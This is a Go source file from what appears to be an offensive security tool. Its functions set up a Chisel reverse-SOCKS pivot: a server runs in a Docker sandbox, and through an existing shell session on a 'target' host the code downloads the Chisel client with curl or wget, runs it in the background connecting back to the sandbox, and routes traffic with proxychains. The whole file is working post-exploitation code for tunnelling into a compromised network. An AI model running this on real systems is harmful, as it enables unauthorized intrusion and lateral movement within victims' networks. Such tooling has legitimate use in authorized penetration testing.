package pivot

import (
	"context"
	"fmt"
	"strings"

	"github.com/0xP4X/drogonclaw-go/internal/sandbox"
	"github.com/0xP4X/drogonclaw-go/internal/shell"
)

// DeployPivot deploys the Chisel server in the sandbox and the client via an active shell session.
// If sandboxIP is empty, the real container IP is resolved automatically via Docker inspection.
func DeployPivot(ctx context.Context, sessionID string, localPort int, sandboxIP string, sb *sandbox.Docker) (string, error) {
	s, ok := shell.GlobalShells.Get(sessionID)
	if !ok {
		return "", fmt.Errorf("session %s not found", sessionID)
	}

	// Resolve the sandbox IP if not explicitly provided
	if sandboxIP == "" {
		sandboxIP = sb.GetContainerIP(ctx)
	}
	if sandboxIP == "" {
		return "", fmt.Errorf("could not determine sandbox IP — pass sandbox_ip explicitly")
	}

	// 1. Download Chisel to sandbox (if not exists)
	dlCmd := "if [ ! -f /usr/local/bin/chisel ]; then curl -sL https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz | gunzip -c > /usr/local/bin/chisel && chmod +x /usr/local/bin/chisel; fi"
	if _, err := sb.Execute(ctx, dlCmd); err != nil {
		return "", fmt.Errorf("failed to download chisel in sandbox: %v", err)
	}

	// 2. Start Chisel server in sandbox (background) and verify it stayed up
	serverCmd := fmt.Sprintf("nohup chisel server -p %d --reverse > /tmp/chisel_server.log 2>&1 &\nsleep 2\npgrep -f 'chisel server' > /dev/null && echo CHISEL_SERVER_UP || { echo CHISEL_SERVER_FAILED; cat /tmp/chisel_server.log; }", localPort)
	serverOut, err := sb.Execute(ctx, serverCmd)
	if err != nil {
		return "", fmt.Errorf("failed to start chisel server: %v", err)
	}
	if !strings.Contains(serverOut, "CHISEL_SERVER_UP") {
		return "", fmt.Errorf("chisel server did not stay running:\n%s", serverOut)
	}

	// 3. Drop Chisel client on the target via the active shell
	// Assumes the target is Linux and has outbound internet; attempts curl then wget as fallback.
	clientDropCmd := fmt.Sprintf(
		`curl -sL https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz | gunzip -c > /tmp/chisel && chmod +x /tmp/chisel || wget -qO- https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz | gunzip -c > /tmp/chisel && chmod +x /tmp/chisel`,
	)
	if out, err := s.Send(clientDropCmd); err != nil {
		return "", fmt.Errorf("failed to drop chisel on target: %v, output: %s", err, out)
	}

	// 4. Run Chisel client on target connecting back to the real sandbox IP.
	// The shell session cannot prove the SOCKS listener is live, so the report
	// states what was dispatched rather than claiming an established pivot.
	clientConnectCmd := fmt.Sprintf("nohup /tmp/chisel client %s:%d R:socks > /tmp/chisel_client.log 2>&1 &", sandboxIP, localPort)
	if out, err := s.Send(clientConnectCmd); err != nil {
		return "", fmt.Errorf("failed to run chisel on target: %v, output: %s", err, out)
	}

	return fmt.Sprintf(
		"[+] Chisel server is running in the sandbox on port %d.\n[+] Chisel client command dispatched on the target (connecting to %s:%d).\n[!] Pivot is NOT verified: check /tmp/chisel_client.log on the target and test the SOCKS proxy before relying on it.\n[i] Once verified, configure proxychains with: socks5 127.0.0.1 1080",
		localPort, sandboxIP, localPort,
	), nil
}

// RouteTraffic updates the proxychains configuration inside the sandbox.
func RouteTraffic(ctx context.Context, subnet string, proxyPort int, sb *sandbox.Docker) (string, error) {
	// Modify /etc/proxychains4.conf in the sandbox
	// Ensure proxychains is installed
	if _, err := sb.Execute(ctx, "apt-get update && apt-get install -y proxychains4"); err != nil {
		return "", fmt.Errorf("failed to install proxychains: %v", err)
	}

	// Update config: remove trailing socks4 line and add our socks5
	cfgCmd := fmt.Sprintf(`sed -i '$d' /etc/proxychains4.conf && echo 'socks5 127.0.0.1 %d' >> /etc/proxychains4.conf && tail -2 /etc/proxychains4.conf`, proxyPort)
	cfgOut, err := sb.Execute(ctx, cfgCmd)
	if err != nil {
		return "", fmt.Errorf("failed to update proxychains: %v, output: %s", err, cfgOut)
	}

	return fmt.Sprintf("[+] proxychains4 config updated:\n%s\n[i] Prefix subsequent commands with 'proxychains4' to route traffic. This does not verify the SOCKS proxy itself.", strings.TrimSpace(cfgOut)), nil
}
